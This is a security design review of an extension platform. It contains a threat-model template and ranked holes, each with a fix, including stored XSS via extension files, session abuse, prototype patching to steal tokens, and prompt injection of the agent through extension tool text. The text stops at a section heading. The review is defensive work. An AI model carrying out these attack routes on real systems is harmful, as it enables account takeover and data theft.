# Security design review: template, checklist, and the first review (X29.1)

Security is the top priority of Nebula, above features and UX (`docs/REQUIREMENTS.md`, "Security first"). This page has three parts:

1. **How a design is reviewed** (sections 1 to 4): the threat model template, the STRIDE checklist, and the sections every ADR must carry.
2. **The first full review** (sections 5 to 8): the system threat model and a ranked list of holes found in the extension architecture, ADR 0002 and the code on `main` at the time of writing, each with a concrete fix and what extensions must redo.
3. **Proposed backlog items** (section 9), for the coordinator to copy into `docs/BACKLOG.md`.

The rules for severity, fix deadlines, revocation and advisories are in `docs/SECURITY-POLICY.md`. The browser limits that are accepted today are in `docs/ISOLATION.md`; this review says which of them are no longer acceptable.

Rule that governs everything below: **an architecture change is an acceptable and expected fix.** A hole is never closed with a note, a doc caveat or a patch around the symptom when the cause is the design.

---

## 1. When a design review is required

A design review (threat model plus checklist) is required, and written down, before implementation lanes start, for:

- every new ADR and every amendment of an ADR;
- any new trust boundary or any change of one: a new origin, iframe, worker, process, token type, cookie, signing key, registry, or external call;
- any new way for extension, tenant, agent or remote content to reach data, the session, the DOM, the network or the file system;
- any new extension point, manifest field, permission, API operation or MCP tool;
- any change to install, update, approval, signing, revocation or the shell's isolation code.

Pure UI work inside an existing boundary is covered by the code checklist (`AGENTS.md` section 9) and the scans (X29.2, X29.4).

Who: the design agent writes the threat model with the design; a reviewer who did not write it re-checks it (reviewer duty, `AGENTS.md` section 11). A design with an open blocker or major finding is not implemented until the finding is closed in the design.

## 2. Threat model template

Copy this block into the ADR (section title "Threat model") or into `docs/<area>-THREAT-MODEL.md` for larger areas. Every heading is required; write "none" or "not applicable, because ..." rather than deleting one.

```
### Threat model: <design name> (<date>, <author>, reviewer: <name>)

#### Assets
What is worth protecting, with the worst case if lost. Name each one:
  A1 <asset> | confidentiality / integrity / availability | owner | worst case
Typical assets: a user session or API token, tenant data (documents, query results), datasource and vault secrets,
the audit log, signing keys and trusted-key lists, the extension catalog and installed bundles, other tenants' data,
the shell's own UI (what the person believes they are clicking), availability of the shell and the server.

#### Trust boundaries
Draw or list each line where data or control passes between parties of different trust. For each: who is on each side,
what enforces it (browser origin, sandbox, server scope check, WASM capability, signature), and what it does NOT stop.
  TB1 <from> -> <to> | enforced by | does not stop

#### Data flows
Numbered flows that cross a boundary: source, destination, data, protocol, authentication, size/rate limits, what is
logged. Mark every flow that carries user data, a credential or code.
  F1 <source> -> <destination> | data | auth | limits | logged

#### Attackers
Which of these are in scope for this design (default: all) and what each can do before the design takes effect:
  - Hostile extension author, signed or unsigned, any registry, any version (including a once-good one that was taken over)
  - Hostile tenant admin (uploads extensions, edits dashboards, registers an OAuth client) in a multi-tenant deployment
  - Hostile or confused user inside a tenant (lower scope than the target)
  - Remote web attacker (a page the victim visits, a link the victim clicks, CSRF, clickjacking)
  - Hostile data (a log line, a field value, a dashboard import, a prompt-injected tool result, a feedback screenshot)
  - Hostile third-party service (datasource, MCP server, OIDC provider, registry, tile server)
  - Network attacker without TLS or with a bad DNS answer
  - Compromised publisher key or registry
  - Insider with operator access (out of scope for confidentiality of the server, in scope for auditability)

#### Abuse cases
For each attacker that matters, one numbered, concrete attack in the form "As <attacker> I do <steps> to get <result>",
with the control that stops it and the test that proves it. Include at least: privilege escalation, data theft,
data egress, UI deception, denial of service, persistence after removal, and "what if the control is bypassed once".
  U1 <attack> | stopped by <control> | test <file or name>

#### STRIDE checklist
See section 3. Every row answered.

#### Residual risk and decisions
What the design deliberately does not stop, why it is acceptable, who accepted it, and how a person would notice it
happening (UI notice, audit entry). An accepted residual risk with no detection is a finding.

#### Response plan
How a hole in this design is closed: what is revoked, what authors must redo (version bump, rebuild, re-sign), how the
kill switch works (disable or revoke without the author), and how long a bad version can keep running in open tabs.
```

## 3. STRIDE checklist (answer every row for the design under review)

| | Question | Nebula specifics to check |
|---|---|---|
| **S**poofing | Can something pretend to be a person, an extension, a tenant, the shell, a publisher or a registry? | Extension id squatting and id clashes (a pack taking another's type id), signer not bound to the extension id, fake shell dialogs drawn by an extension or a sandboxed frame, `postMessage` sender identity (`event.source` and port, never `event.origin` alone because a sandbox origin is `null`), OAuth client names, unauthenticated registry index, DNS rebinding on outbound calls. |
| **T**ampering | Can data, code or settings be changed by someone not allowed? | Bundle swapped after approval (hash pinning), package changed in the store, import map redirect, intrinsics and platform prototypes patched in a shared realm, saved dashboards and options as hostile data, storage written by another extension, CSRF on writes, index replay or rollback. |
| **R**epudiation | Can an action happen with no trustworthy record? | Audit entries for install, grant, enable, disable, revoke, key change, token creation, admin actions made through an extension's calls (is the acting extension recorded?), page capture notices, advisory acknowledgement. |
| **I**nformation disclosure | Can data reach someone or something it should not? | Frames given to code that can leave (egress by navigation, WebRTC, DNS prefetch, `window.open`, links), other extensions' storage, cross-tenant reads of content, keystrokes in shell inputs seen by extension listeners, API responses shown once (tokens) read through patched prototypes, error text and logs, screenshots and page context, session token in `sessionStorage`. |
| **D**enial of service | Can one actor take away availability from others? | Busy loop or allocation in the shell realm, message floods across a bridge, huge frames or exports, unbounded registrations (OAuth clients, extension uploads), SSRF-style slow outbound calls, a hung `mount()`, regex and schema compile cost. |
| **E**levation of privilege | Can an actor gain more power than granted? | An extension with an empty permission set calling `/v1` with the viewing admin's session, scope narrowing for agents and tokens, step-up for sensitive operations, tenant admin becoming operator, sandbox escape flags (`allow-same-origin`, `allow-top-navigation`, `allow-popups`), content served same-origin with no CSP, the viz facade that is advisory, unsigned or differently signed update of a signed extension. |

Two further questions that STRIDE does not prompt, asked of every design:

- **Revocation**: if this component is found hostile tomorrow, how fast can it be stopped, for every tenant, with the author absent, including in pages that are already open?
- **Fail-closed**: when a check cannot run (index unreachable, key missing, schema not compilable, bridge message malformed), does the design refuse or continue?

## 4. Sections every ADR must carry

Every ADR (`docs/adr/`, `docs/decisions/`) has these sections in addition to context, decision and consequences. A pull request that adds an ADR without them is incomplete, and the reviewer returns it.

1. **Threat model**: the block from section 2.
2. **Security requirements**: numbered, testable sentences ("the sandbox document carries `Content-Security-Policy: sandbox allow-scripts`"), each mapped to a test in section 3 of the same ADR or to a backlog item.
3. **Permissions and approvals**: what the person or admin is shown at install and at first use, in plain words, and what is not shown.
4. **Failure and revocation**: the response plan from the template, including what authors redo.
5. **Open risks**: accepted residual risks with an owner and a review date.

Existing ADRs get their section as part of X29.1: ADR 0002 has it now (section 14), ADR 0001 has it (section "Threat model"). Reviewers add the missing sections to older ADRs as they touch them.

---

## 5. The first review: scope, method, honesty

**Scope**: the extension architecture as a whole and ADR 0002 (visualizations as extensions) as proposed, including the planned sandboxed iframe. Read: `AGENTS.md`, `docs/REQUIREMENTS.md` (Security first), `docs/BACKLOG.md` X29, `docs/ISOLATION.md`, ADR 0001 and 0002, `docs/VISUALIZATIONS.md`, review pass 41 (R41-01 to R41-06), and the code in `core/server/httpapi` (`shell.go`, `server.go`, `assets.go`), `shell/boot.js`, `shell/native.ts`, `shell/app.ts` (`loadExtension`), `packages/sdk/src/host.ts`, `core/server/extstore` (install, update, rollback, revoke, trusted keys), `core/server/extsrc` (signature check, registry index), `core/server/sign`, `core/server/extensions`, `core/server/manifest` (catalog), `core/server/wasmhost` (permissions, outbound HTTP), `core/server/extkv`, `core/server/auth` (cookies, CSRF, OAuth), `core/server/agent` (tool set, MCP client), `core/server/viz`.

**Method**: reading code and docs against the attacker list in section 2, then tracing each abuse case to the line that stops it. **Nothing was exploited or run** for this review: every finding below is "confirmed by reading the code" unless marked "reasoned" (follows from a browser rule, needs a test to prove). The first task of each fix is the failing test that reproduces the hole; that test is named in the backlog item.

**Not reviewed in depth** (no finding does not mean safe): the WASM host's memory, CPU and time limits and the KV quota; datasource connectors beyond the SSRF guard that wasmhost uses; the vault; OIDC login; the Explorer, Trace and Dashboards modules; the feedback and page-capture code beyond `docs/ISOLATION.md`; the Docker and deploy files; supply chain of npm and Go dependencies (X29.2 covers it). A second pass on these is proposed as X30.20.

## 6. System threat model (summary)

### Assets

| # | Asset | Worst case |
|---|---|---|
| A1 | User session (HttpOnly cookie, CSRF cookie, bearer token in `sessionStorage` for `#token=` logins) and API tokens | Account takeover, silent admin actions |
| A2 | Tenant data: datasource query results, dashboards, saved objects, extension storage | Cross-tenant or cross-extension disclosure |
| A3 | Secrets: vault entries, datasource credentials, MCP tokens, OAuth codes | Credential theft |
| A4 | Trust anchors: trusted publisher keys per tenant, registry index keys, operator keys, the revocation list | Hostile code installed as trusted, or a revocation silently dropped |
| A5 | Installed extension code and the extension catalog (content addressed by id and rev) | Code swapped or served in a more powerful context than approved |
| A6 | The shell UI and what the person believes they approve (confirm, consent, token reveal, page-capture notice) | Consent obtained by deception |
| A7 | Audit log | Actions that cannot be attributed |
| A8 | Availability of the shell and the server | One tenant or one extension denies service to others |

### Trust boundaries (as built, then as proposed)

| # | Boundary | Enforced by today | What it does not stop |
|---|---|---|---|
| TB1 | Browser to server | Session cookie (HttpOnly, SameSite=Lax), CSRF header and same-origin check on writes, scopes per operation, tenant from the principal | Anything running in the shell's origin can send these credentials (TB3) |
| TB2 | Tenant to tenant | Tenant taken from the principal in handlers; per-tenant SQLite rows; tenant scoped catalog assignment | Content addressed assets under `/ext/{id}/{rev}/` are global and unauthenticated (S-001) |
| TB3 | **Shell to extension web code** | Same realm: closed shadow roots, frozen ECMAScript intrinsics, locked `fetch`, `native.ts` captured DOM calls, CSP `default-src 'self'` | Not a boundary against hostile code (`docs/ISOLATION.md` limits 1 to 8); the session and every `/v1` call are reachable (S-002) |
| TB4 | Extension to extension (web) | Closed roots, `ctx.points`, sealed Preact | Shared realm, shared origin storage, shared platform prototypes, no server check of storage ownership (S-003, S-006) |
| TB5 | Extension WASM to host | Capability set from manifest permissions, SSRF guarded outbound client, no redirects | The only boundary that is a real sandbox today |
| TB6 | Publisher to tenant (supply chain) | Minisign signature over the archive bound to id@version, index replay protection, revocation list, tenant unsigned policy | Signer is not bound to the extension id (S-004); revocation gaps (S-005) |
| TB7 | Agent and MCP | Principal scopes, per-tool approval, host allowlist for external MCP servers, untrusted-data markers in prompts | Extension supplied text is model visible (S-012) |
| TB8 | **Planned**: shell to sandboxed frame (ADR 0002) | Not built | Designed in ADR 0002 section 15 |

### Data flows that matter most

F1 `/v1/boot` -> import map -> `import("@ext/<id>")` (code from the catalog enters the shell realm). F2 extension code -> `fetch("/v1/...")` with the viewing user's session. F3 query frames -> `VizHost` -> type code (data enters extension code). F4 extension asset request `/ext/{id}/{rev}/web/*` (unauthenticated, global). F5 registry index and package download -> install (code and revocations enter). F6 agent tool call -> `/mcp` -> handlers (the model acts with a person's scopes). F7 OAuth dynamic client registration (anonymous) -> consent.

### Attackers in scope

All attackers in the template apply. The ones that drive the ranking: **hostile extension author** (any registry, signed or not, including a pack with an empty permission set that is shown as "No permissions"), **hostile tenant admin** in a multi-tenant deployment, **remote web attacker** (links, CSRF), **hostile data** (prompt injection), **compromised publisher key or registry**.

---

## 7. Ranked hole list

Ranking is by severity, then by how easily it is exploited, then by how much the fix changes. IDs are `S-nnn` (stable names for this review; backlog ids are in section 9). "Who must redo" uses the vocabulary of `docs/SECURITY-POLICY.md` section 6: **rebuild** (the author changes the source), **bump** (new version), **re-sign** (new signature, same key unless the key is suspect), **revoke** (operator revokes the named versions), **none** (core only).

### Blockers

#### S-001 BLOCKER: extension files are served as same-origin documents with no CSP, no sandbox and no authentication, and are addressable across tenants (confirmed by reading)

- **Where**: `core/server/httpapi/server.go` `serveExtAsset` (`GET /ext/{id}/{version}/{path...}`), `core/server/httpapi/assets.go` `serveAssetBytes`, `core/server/manifest/manifest.go` `Catalog.Content`, `core/server/extstore/store.go` (rev is `<version>-<digest16>`, known to whoever uploaded the package).
- **Attack**: a hostile tenant admin (or any publisher whose package a tenant installed) puts `web/page.html` (or `.svg`) in a package, uploads or publishes it, and sends a victim the link `/ext/<id>/<rev>/web/page.html`. The server answers with `Content-Type: text/html` (from the extension) and none of the shell's headers: no CSP, no `frame-ancestors`, no COOP. The page runs as the server's origin with the victim's cookie, so it is a stored XSS with full session power: `fetch("/v1/...")` with the CSRF cookie, then everything in S-002. `Catalog.Content(id, rev)` is global and `serveExtAsset` does not authenticate or check that the caller's tenant has that content assigned, so tenant A's content is served to tenant B's user and to anonymous visitors. It also runs with no approval: the extension may be pending, disabled, or never granted anything.
- **Fix (architecture)**:
  1. `serveExtAsset` requires an authenticated principal and only serves content that is assigned to the principal's tenant (`Catalog.ForTenant`), plus the shell's own boot path for the same check. Anonymous requests get 404.
  2. Every `/ext/` response carries `Content-Security-Policy: sandbox; default-src 'none'; frame-ancestors 'none'`, `X-Content-Type-Options: nosniff`, `Cross-Origin-Resource-Policy: same-origin`, and `Content-Disposition: attachment` for any type outside the allowlist. A response with `sandbox` gives a navigated document an opaque origin, so the cookie, storage and `/v1` are out of reach even if someone navigates to it. (This header does not affect `import()` of JavaScript modules: a module is evaluated under the importing page's CSP.)
  3. Serve only an allowlist of types from `web/`: `.js .mjs .css .json .map .png .jpg .webp .gif .woff2 .wasm .txt`. Refuse `.html .htm .xhtml .svg .xml .pdf` and unknown types at serve time and at install (`nebula ext scan` rule, X29.2). SVG is allowed only as an `<img>` target through a rewritten `data:` URL built by the kit, never as a document.
  4. A `Content-Type` from the allowlist table only; never `DetectContentType` (sniffing) for extension files.
- **Who must redo**: extensions that ship `.html` or `.svg` in `web/` must move that content into the bundle (a template string rendered through the kit) or use `<img src>` data URLs, then **bump, rebuild, re-sign**. Core: none beyond the fix. There is no flag to allow such files; versions that ship them are refused at install and their files are not served. Release note and an advisory (`docs/SECURITY-POLICY.md` section 7) for any registry package found to contain them: **revoke** those versions.
- **Test**: e2e fixture with `web/x.html` and `web/x.svg` in tenant A; tenant B user and an anonymous client both get 404; the owner gets the file with the `sandbox` CSP; navigating the browser to it cannot read `document.cookie` or call `/v1/boot`.

#### S-002 BLOCKER: web extension code holds the user's full session; declared permissions do not gate the REST API; a pack with "No permissions" is not constrained (confirmed by reading; the project documents it as limit 5)

- **Where**: `docs/ISOLATION.md` limits 3 and 5, `packages/sdk/src/host.ts` (`ctx.api.fetch` path check is a guard rail), `core/server/wasmhost/perms.go` (permissions are parsed only for the WASM host), `core/server/extensions/service.go` (`Granted` is stored and compared but not consulted when a REST call arrives), pass 41 R41-02.
- **Attack**: a signed or unsigned extension, including a visualization pack that asks for no permission and is shown as "No permissions" in the store, is loaded into the shell realm. Its `activate()` runs `fetch("/v1/...")` with the cookie and the CSRF cookie it can read (`nebula_csrf` is deliberately JavaScript readable). When the person viewing it is an admin it can: add a trusted publisher key, install and approve another package with all permissions, change tenant policy (`allowUnsigned`), mint API tokens, read and change datasources and vault references, enable or disable other extensions, read all data of all panels. The permission dialog protects nothing for web code; what an extension may do is "whatever the person using it may do". For packs "from other repositories" (the stated goal of ADR 0002) the consent shown is false.
- **Fix (architecture, in phases)**:
  1. **Isolation level `iframe` becomes the default for every extension not signed by a key on the operator's first-party list.** Web code runs in a sandboxed frame (ADR 0002 section 15) with an opaque origin, no cookie, no storage, no `/v1` access. All platform calls go through the shell's bridge, which checks the extension's *granted* permissions against a server-defined map from permission to allowed operations (`permission -> operationIds`, written once in the OpenAPI spec as `x-nebula-ext-permission`) and calls the API itself. The extension never holds a credential. In-realm loading remains only for first-party keys (`web.isolation: "realm"` is accepted only with a first-party signature, checked at install and again by the shell).
  2. **Server side enforcement as the second line**, so a bug in the bridge does not reopen the hole: the shell requests a short-lived **extension-bound capability token** for each frame (JWT-like, opaque, 60 s, audience = tenant + extension id + rev, scopes = intersection of the user's scopes and the extension's granted permissions, bound to the session id, refused for the sensitive operation list in item 3). Requests made with it are logged with the extension id in the audit entry (`actor: user, via: ext:<id>@<ver>`).
  3. **Step-up for sensitive operations** whichever code asks: `addTrustedKey`, `removeTrustedKey`, `installExtension`, `updateExtension`, `rollbackExtension`, `setStorePolicy`, grant of permissions, token creation, vault write, user and role changes, `setPolicy` of extensions. These need a fresh WebAuthn assertion (or, when the operator has no authenticators, a password re-entry in a closed shell dialog plus the TOFU rate limit) produced by the shell's own surface and bound to the operation and its request digest. A cookie alone never suffices. This also stops a confused-deputy case from the agent surface.
  4. `nebula_csrf` stays readable only by shell-origin code; in sandboxed frames it does not exist.
- **Who must redo**: extension authors build with `@nebula/sdk` bridge mode (`nebula ext build --isolation iframe`, the default after X30.2); extensions that touch `document` outside their root, `window.parent` or the shell DOM must be changed (those uses were never supported). Every third-party extension: **bump, rebuild, re-sign**; the manifest carries `web.isolation` and `web.integrity` (S-007). First-party extensions are rebuilt in place and re-signed with the first-party key. Existing installs of third-party extensions that have not been rebuilt run in a compatibility frame with a visible "legacy mode" label and only the permissions already granted (read-only API subset) until the author ships a new version; after the deadline in the advisory they are **revoked** (policy section 5).
- **Test**: hostile fixture with an empty permission set tries `fetch("/v1/extensions")`, `document.cookie`, `sessionStorage`, `parent.document`, the cookie CSRF header and each sensitive operation; all fail in iframe mode, and the server refuses a token bound to another extension.

### Majors

#### S-003 MAJOR: any extension can read and write any other extension's storage (confirmed by reading)

- **Where**: `core/server/extkv/extkv.go` handlers (`extStorageList/Get/Put/Delete`) take `extId` from the URL and check only the user's scope; `api/openapi.yaml` `/v1/ext-storage/{extId}/{scope}`. The `kv:read:<id>` permission is checked only in the SDK (`packages/sdk/src/host.ts`), which is the code an attacker does not have to call.
- **Attack**: extension B (or any holder of a read token) does `fetch("/v1/ext-storage/<A>/user")`, then PUTs a poisoned document into A's storage (the tenant scope when the victim is an admin). Persistence and data theft across extensions.
- **Fix**: server enforces ownership. With S-002 the capability token names the extension, and `extkv` accepts `extId == token.ext` or a granted `kv:read:<id>` (read only, list only keys the owner marked `shared: true`). Direct session calls (the shell's own and tests) must pass `extId` of a core extension explicitly or be refused for non-owner. Reads of another extension's data are audited.
- **Who must redo**: extensions that read others' storage declare `kv:read:<id>` and bump; core: none. Extensions that stored secrets in tenant scope must rotate them (the data may have been read): note in the advisory.

#### S-004 MAJOR: no binding between an extension id and the key that signs it; ids are first come first served (confirmed by reading)

- **Where**: `core/server/extstore/store.go` Update (`act.signer != "" && v.signer == ""` is the only signer rule), `verify`, `AddTrustedKey`; `core/server/extsrc` `VerifySignature` (signature bound to `id@version` but any trusted key may sign any id); `core/server/manifest` and `viz` (no reserved prefixes: `nebula.*`).
- **Attack**: (a) a tenant trusts publisher P's key for P's extensions; P (or anyone with P's key) publishes `nebula.viz-basic` or a new "update" of a competitor's extension, signed by that key: it is accepted as signed, because every key in the ring is valid for every id. (b) A compromised key of one publisher is a compromise of every extension of the tenant. (c) A hostile tenant admin uploads an extension that claims a first-party id and a first-party viz type id; in that tenant the first-party pack is "blocked" (R41-03).
- **Fix**: signer pinning. At first install the `(extension id, key id)` pair is recorded (trust on first use shown in the approval dialog with the key's label and fingerprint). An update must be signed by the pinned key, or by a successor named in a **key rotation statement** signed by the old key (`rotatesTo`, in the package or the registry index). Different key: refused with `signer_changed`, resolved only by an admin step-up (S-002 item 3). Namespaces: the registry index declares `namespaces: { "<prefix>": ["<key id>"] }`; the operator config lists first-party prefixes (`nebula.`) that only first-party keys may use, enforced at upload, install and update on every path (R41-03 fix list). Each trusted key can be scoped when added: `addTrustedKey(publicKey, label, ids: ["acme.*"])`.
- **Who must redo**: publishers declare their namespace in the registry and keep a stable key; third parties that used an id under another's prefix rename (new id, **rebuild, bump, re-sign**) and the old ones are **revoked**. Tenants re-confirm pins once after upgrade (one admin screen, no data lost).

#### S-005 MAJOR: revocation is weaker than the policy requires (confirmed by reading)

- **Where**: `core/server/extstore/revoke.go`, `core/server/extsrc/source_registry.go`, `core/server/registry/registry.go`, `core/server/httpapi/server.go` `serveExtAsset`, `shell/app.ts`.
- **Gaps**:
  1. A revocation names one exact version or `*`. No range ("< 1.4.2"), no "revoke every version signed by key K", no minimum safe version, so rollback and reinstall of an unrevoked vulnerable release stay possible.
  2. `Refresh` deletes and re-inserts all revocations of a registry that answered: a registry that stops listing an entry (compromise, mistake, rollback of the index within a valid serial) un-revokes it for every tenant. Revocations are not sticky.
  3. Index signature is checked "when index keys are configured": a registry without index keys serves an unauthenticated list over http or https; a network attacker or a compromised mirror can drop revocations (replay protection only catches a lower serial).
  4. Removing a trusted key (`RemoveTrustedKey`) does not touch versions already installed from it; a compromised key cannot be cut off from a tenant's running extensions except by revoking each by hand.
  5. Open pages keep running a version revoked after load until reload; there is no push.
  6. A revocation carries only a free-text reason: no severity, no fixed-in version, no author contact, no deadline, no machine readable action.
- **Fix**: the advisory feed and the revocation model in `docs/SECURITY-POLICY.md` sections 5 to 8: advisories with semver ranges and key ids, sticky local revocation state (an entry is only removed by a newer signed advisory that says `withdrawn`, not by absence), operator index keys mandatory for every non-`file:` registry (refuse to start a registry without keys unless `registry.allow_unsigned_index` is set per registry, loudly), key revocation (`revokedKeys` in the feed; a revoked key's installed versions become `blocked` until re-signed), a `minSafeVersion` per extension, and a **kill switch event**: `revocation.changed` on the server event stream makes every open shell unload the extension (dispose, remove its roots, drop its commands) within seconds without reload, and the boot payload already excludes it.
- **Who must redo**: authors named in an advisory ship a fixed version (**bump, rebuild, re-sign**); revoked versions are **revoked**; operators set index keys. Registries republish their index with a signature.

#### S-006 MAJOR: the shell's secrets are typed and displayed in a realm that extension code shares (confirmed by reading for prototypes; reasoned for key events)

- **Where**: `shell/boot.js` (what is frozen and locked), `shell/native.ts` (what is captured), `docs/ISOLATION.md`, `shell/dialogs.ts` and the token reveal and confirm dialogs.
- **Attack**: boot.js freezes the ECMAScript intrinsics and locks `fetch`, `attachShadow` and a list of DOM methods, but not the platform prototypes the shell itself uses: `Response.prototype` (`json`, `text`), `Body`, `Headers`, `EventTarget.prototype.addEventListener`, `URL`, `Storage.prototype`, `XMLHttpRequest`, `Event` getters. An extension patches `Response.prototype.json` and reads every JSON response the shell fetches afterwards, including the response that shows a newly created API token or secret once. `keydown` and `input` events from a closed shadow root are composed: a `document.addEventListener("keydown", ...)` in an extension sees the keys typed into the shell's password, re-authentication and token fields even though it cannot see the root. (Both depend on the browser rules and need e2e confirmation; the fix does not depend on the result.)
- **Fix**: (1) in the isolation levels of S-002, third-party code never shares the realm, so the problem goes away for it. (2) For the first-party realm, freeze the platform prototypes the shell relies on (`Response`, `Request`, `Headers`, `Body` mixin, `EventTarget`, `Storage`, `URL`, `URLSearchParams`, `XMLHttpRequest`, `Blob`, `FormData`) in `boot.js`, and make the shell call captured copies (`native.ts` pattern). (3) Do not type secrets into the document: step-up uses WebAuthn (S-002 item 3); secrets shown once (new token) are rendered by a shell-owned `<dialog>` in a **same-site cross-origin shell frame** (`/_shell/secure.html`, `sandbox="allow-scripts allow-same-origin"` on its own origin) or copied to the clipboard by the server-signed copy flow, so no listener in the main document sees them. (4) Stop using `sessionStorage` for the `#token=` bearer outside development: the production flow is the HttpOnly cookie only, and `#token=` is refused unless `server.dev_tokens=true`.
- **Who must redo**: nothing for authors beyond S-002. Anything that assigned to a platform prototype (a polyfill) fails and must be removed (**rebuild, bump, re-sign**).

#### S-007 MAJOR: no integrity pinning of extension code between approval and execution (confirmed by reading)

- **Where**: `shell/boot.js` builds the import map from `/v1/boot` with no `integrity` metadata; `shell/app.ts` `loadExtension` imports by URL; the manifest has no list of file hashes; ADR 0002 "bundle hash pinning" is only a proposal.
- **Attack**: a file under `web/` changed after approval (a writable package directory, a compromised mirror or CDN in front of the server, a stale cache) is executed with no check. The signature covers the archive at install, nothing covers what the browser fetches later. Content addressed rev names help only if nobody can write the directory.
- **Fix**: the package carries `web.integrity` (sha384 per file, generated by `nebula ext build`, covered by the archive signature); the server writes `integrity` entries into the import map (`{"imports": {...}, "integrity": {"/ext/..": "sha384-..."}}`, supported by current browsers) and into every iframe `<script integrity>` and `fetch(..., {integrity})`; the shell refuses to load a module whose digest is not in the signed list; `nebula ext verify` recomputes. The server re-verifies the directory against the stored package digest at start and every N minutes (`VerifyDir` exists and is used by `ensure`; make it periodic and fail the extension closed with an audit entry).
- **Who must redo**: all extensions: **rebuild, bump, re-sign** (the manifest gains `web.integrity`); older versions without it are accepted for one minor release, shown as "no integrity list", then refused.

#### S-008 MAJOR (design, ADR 0002): the "frames-only facade" is advisory and `ctx.viz.impl()` leaks frames and implementation objects (pass 41 R41-01 and R41-02, re-ranked)

- **Where**: ADR 0002 section 10, `packages/sdk/src/viz.ts`, `viz-registry.ts`.
- **Fix**: the sandbox runtime (ADR 0002 section 15): third-party packs mount only in the frame, receive frames by message, and have no `ctx`; `impl()` is removed from the facade (the registry's internal accessor is held by the shell); the registered object is a frozen wrapper bound once; `register` only for ids the resolved list says the extension owns. Until the frame lands, in-realm mounting is limited to first-party signed packs and every other pack is `blocked` with "needs sandbox support" (fail closed, not "works with a warning").
- **Interim control (R44-01, NEBULA-SA-2026-0002, done)**: `viz.List` blocks every pack that is not first-party ("needs sandbox support"); the dev and test key `viz.allow_in_realm_packs` is refused in production starts. See docs/INTERFACES.md for the definition of first-party.
- **Who must redo**: viz packs: **rebuild with `nebula ext build --kind viz` (bridge entry), bump, re-sign**. Pack source that reads `ctx` beyond `viz`, `log`, `toast` is flagged by the scanner and refused.

#### S-009 MAJOR (design, ADR 0002): id clash resolution favours the alphabetically first extension and is checked on one path only (pass 41 R41-03, R41-04, R41-06; confirmed)

- **Fix**: one function `CheckInstall` called by service install, store install, upload, update, rollback and by `viz.List` (as a backstop); first-party and namespace ownership (S-004) decide, never sort order; a clash on update is a refusal; aliases are ids and obey the same rule; a revoked or blocked extension never owns an id (today `viz.List` assigns `owner` before looking at `packState`, so a revoked pack keeps blocking the legitimate one: a denial of service on the replacement); the Go validator checks id format, lengths, enums, `bundle` path, alias count.
- **Who must redo**: packs with clashing ids rename (**bump, re-sign**).

### Mediums

#### S-010 MEDIUM: CSP allows inline script and inline style, and has no Trusted Types policy (confirmed)

- **Where**: `core/server/httpapi/shell.go` `shellCSP`: `script-src 'self' 'unsafe-inline'`, `style-src 'self' 'unsafe-inline'`.
- **Risk**: any markup injection into the light DOM (a shell bug, a sanitizer bypass, `innerHTML` in kit code) runs as script. The reason (inline import map) is avoidable.
- **Fix**: per-response nonce (`serveShell` already rewrites `index.html`): `script-src 'self' 'nonce-<n>'`, boot.js reads `document.currentScript.nonce` and applies it to the import map element; extension styles use constructed stylesheets (`adoptedStyleSheets`) which are not blocked by `style-src`, and the shell's few inline styles move to classes; add `require-trusted-types-for 'script'; trusted-types nebula-shell` with one policy in the shell for the places that need HTML (markdown sanitizer). Also add `Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(), usb=(), serial=(), display-capture=(self)` and `Cross-Origin-Resource-Policy: same-origin`, and `X-DNS-Prefetch-Control: off`.
- **Who must redo**: extensions that create `<style>` elements or inline event handlers use the kit's style API (**rebuild, bump**). Core: shell change.

#### S-011 MEDIUM: boot payload and extension text can deceive (reasoned)

Extension-controlled text appears in shell surfaces: `notify({title, body})` for load errors uses `err.message` from the extension, manifest names and descriptions in dialogs, the page-capture notice ("<name> took a picture"), dashboard panel titles drawn by packs. A hostile extension can phrase an error as "Session expired, sign in again at ..." or imitate a shell dialog inside its own panel. **Fix**: shell notices render extension text as a quoted, attributed, length capped string (`"<ext name>" says:`) in a distinct style; nothing an extension supplies is drawn in the shell's own dialog titles or buttons; the sandbox frame is clipped to its panel and a provenance badge (name, signer, "third party") is part of the panel chrome, drawn by the shell outside the frame (ADR 0002 section 15.8). **Who must redo**: none.

#### S-012 MEDIUM: the agent and MCP surface treats extension and tool text as instructions' neighbour (reasoned)

- **Where**: `core/server/agent` (`toolset.go`, `run.go`, `mcpclient.go`), `shell/app.ts` `syncExtCommands` (extension actions and commands become agent-visible `ext.<id>.<name>` with the extension's own description and JSON schema).
- **Risks**: (1) tool descriptions, action schemas and manifest text written by an extension are model-visible and can carry prompt injection that makes the agent call destructive tools with the user's scopes (the confirmation exists for tools marked `needsApproval`; `safe: true` on an extension action skips it, and the extension chooses that flag). (2) An external MCP server on the allowlist returns hostile tool results (the prompt marks them as data, which is a mitigation, not a control). (3) `checkMCPURL` checks the host name against the allowlist at save and connect; unlike the WASM host's client there is no dial-time check of the resolved address, so an allowlisted name that resolves (or is rebound) to a private or metadata address is reachable (reasoned: `mcpclient.go` builds its own client; confirm that wiring passes a guarded transport).
- **Fix**: extension supplied `safe` is ignored: destructive unless the *server-side* manifest review (scanner and signature) marks a read-only operation by operationId; agent runs get a scope ceiling lower than the user's (`agent:run` scope with an explicit list, `needsApproval` for every write, regardless of `ApproveAuto`, on tenant-wide objects); tool text from extensions is truncated, stripped of markup and wrapped as data; a guarded dialer (shared with `wasmhost` `newHTTPClient`) for MCP and OIDC and registry fetches; per-run budgets and a visible record of each tool call. **Who must redo**: extensions that declared `safe: true` actions re-declare with operationIds (**bump, rebuild, re-sign**).

#### S-013 MEDIUM: OAuth dynamic client registration is anonymous and unbounded in effect (confirmed)

- **Where**: `core/server/auth/oauth.go` `hOAuthRegister`.
- **Risks**: per-IP rate limit only and a global `MaxClients` count, so a slow anonymous script fills the table and blocks every real MCP client (denial of service on connecting agents); `client_name` (100 chars) is attacker text on the consent page; clients never expire; a redirect URI on any `https` host is accepted without being shown to the approver.
- **Fix**: clients that have never completed a consent expire after 24 h and do not count toward the cap after that; the cap is per source IP range and global with eviction of unused first; the consent page shows the redirect host and "unverified client" in a fixed, shell-styled label, the name is shown as quoted text under it; registration is refused when `Origin` is a browser origin other than the shell's (a web page cannot register clients for its visitors); audit each registration. **Who must redo**: none (MCP clients re-register transparently).

#### S-014 MEDIUM: ADR 0002 sandbox as proposed has holes (design review of the iframe proposal; see ADR 0002 section 15)

